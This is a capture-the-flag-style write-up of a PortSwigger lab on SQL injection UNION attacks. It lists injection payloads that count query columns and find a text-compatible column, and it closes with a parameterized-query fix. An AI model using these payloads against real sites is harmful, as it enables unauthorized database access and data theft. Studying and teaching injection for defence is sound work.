# Lab: SQL injection UNION attack, finding a column containing text

**Difficulty:** Practitioner  
**Topic:** SQL Injection / UNION Attack  
**Status:** ✅ Solved  
**Lab:** `https://portswigger.net/web-security/sql-injection/union-attacks/lab-find-column-containing-text`

## Goal
The product category filter is vulnerable to SQL injection and query results are returned in the response. Determine how many columns the query returns, then identify which column can hold string data. The lab provides a random value — make it appear in the query results.

## Vulnerability
The `category` parameter is concatenated directly into the SQL query without parameterization:

```sql
SELECT name, price, description FROM products WHERE category = '<input>'
```

An attacker can append a `UNION SELECT` and retrieve data from other tables. But `UNION` requires:
- the same number of columns on both sides;
- compatible data types for each column.

## Exploit

1. **Determine the number of columns.**
   Inject `NULL`s one by one until the error disappears:

   ```
   ' UNION SELECT NULL--
   ' UNION SELECT NULL, NULL--
   ' UNION SELECT NULL, NULL, NULL--
   ```

   The third payload succeeds — the query returns **3 columns**.

2. **Find a column compatible with string data.**
   Replace each `NULL` with the random string value provided by the lab, one column at a time:

   ```
   ' UNION SELECT 'abcdef', NULL, NULL--
   ' UNION SELECT NULL, 'abcdef', NULL--
   ' UNION SELECT NULL, NULL, 'abcdef'--
   ```

   If a payload throws an error, that column is not string-compatible (e.g. numeric). The payload that succeeds reveals a string-compatible column.

3. **Submit the result.**
   The random value now appears in the response, and the lab is solved.

## Why it worked
- `UNION SELECT NULL, ...` reveals the column count via error/no-error.
- `NULL` is compatible with any type, so it is safe for counting.
- Replacing `NULL` with a string tests type compatibility per column — an error means the column expects a different type.
- The column that accepts the string is the one rendered in the response.

## Fix
Use parameterized queries (prepared statements) so user input is never concatenated into SQL:

```python
cursor.execute(
    "SELECT name, price, description FROM products WHERE category = ?",
    (category,)
)
```

Also validate/whitelist the `category` parameter.

## Takeaway
After counting columns with `NULL`, test each column with a string literal to find which ones accept text. That tells you where to place the data you want to extract in the next step.
